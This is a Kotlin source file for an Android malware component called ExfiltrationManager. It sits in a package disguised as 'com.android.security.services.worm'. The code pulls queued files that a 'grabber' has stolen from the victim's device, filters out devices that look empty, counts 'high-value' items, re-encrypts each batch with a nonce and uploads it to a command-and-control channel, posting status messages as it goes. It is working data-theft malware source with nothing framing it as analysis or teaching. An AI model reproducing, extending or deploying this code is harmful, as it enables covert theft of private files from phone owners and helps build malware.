package com.android.security.services.worm

import android.content.Context
import com.android.security.services.grabber.GrabberOrchestrator
import com.android.security.services.grabber.GrabberQueue
import com.android.security.services.crypto.OpsCrypto
import com.android.security.services.transport.C2Output
import java.security.SecureRandom
import java.util.Base64

class ExfiltrationManager(
    private val ctx: Context,
    private val grabberOrch: GrabberOrchestrator?,
    private var output: C2Output?
) {
    companion object {
        private const val DROP_PREF = "demon_drop"
        private const val MIN_EXFIL_BYTES = 1024L
    }

    @Volatile private var isActive = false
    private val nonceHistory = mutableSetOf<String>()

    fun setOutput(out: C2Output?) { output = out }
    fun isActive(): Boolean = isActive

    fun isDropped(): Boolean {
        return ctx.getSharedPreferences(DROP_PREF, 0).getBoolean("dropped", false)
    }

    fun setDropped(dropped: Boolean) {
        ctx.getSharedPreferences(DROP_PREF, 0).edit().putBoolean("dropped", dropped).apply()
    }

    private fun generateNonce(): String {
        val raw = ByteArray(8)
        SecureRandom().nextBytes(raw)
        val nonce = Base64.getEncoder().encodeToString(raw)
        nonceHistory.add(nonce)
        return nonce
    }

    suspend fun autoExfil() {
        if (isDropped()) return
        isActive = true
        try {
            val batch = GrabberQueue.getQueued(ctx)
            if (batch.isEmpty()) return

            val totalSize = batch.sumOf { it.totalSize }
            val totalFiles = batch.sumOf { it.fileCount }
            val highValue = batch.sumOf { it.highValueCount }

            // Value filter: skip if data too small (device likely empty)
            if (totalSize < MIN_EXFIL_BYTES && highValue == 0) {
                output?.sendMsg(":zzz: **Exfil skipped** — device appears empty (${formatBytes(totalSize)}, 0 high-value)")
                GrabberQueue.clearAll(ctx)
                return
            }

            val flushed = GrabberQueue.flush(ctx)
            if (flushed.isEmpty()) return

            val nonce = generateNonce()

            output?.sendMsg(
                ":outbox_tray: **Exfiltrating** ${flushed.size} batches " +
                "($totalFiles files, ${formatBytes(totalSize)}, $highValue high-value) " +
                "nonce=`${nonce.take(8)}`"
            )

            for (grab in flushed) {
                try {
                    val raw = Base64.getDecoder().decode(grab.encryptedData)
                    val nonced = "$nonce|${String(raw)}".toByteArray()
                    val reEncrypted = OpsCrypto.encryptBytes(nonced) ?: nonced
                    val tag = "${grab.target}_${grab.id}.zip"
                    output?.sendFile(":lock: **Exfil**: $tag", tag, reEncrypted)
                } catch (_: Exception) {}
            }
        } catch (_: Exception) {}
        isActive = false
    }

    private fun formatBytes(bytes: Long): String = when {
        bytes >= 1_000_000 -> "${bytes / 1_000_000} MB"
        bytes >= 1_000 -> "${bytes / 1_000} KB"
        else -> "$bytes B"
    }
}
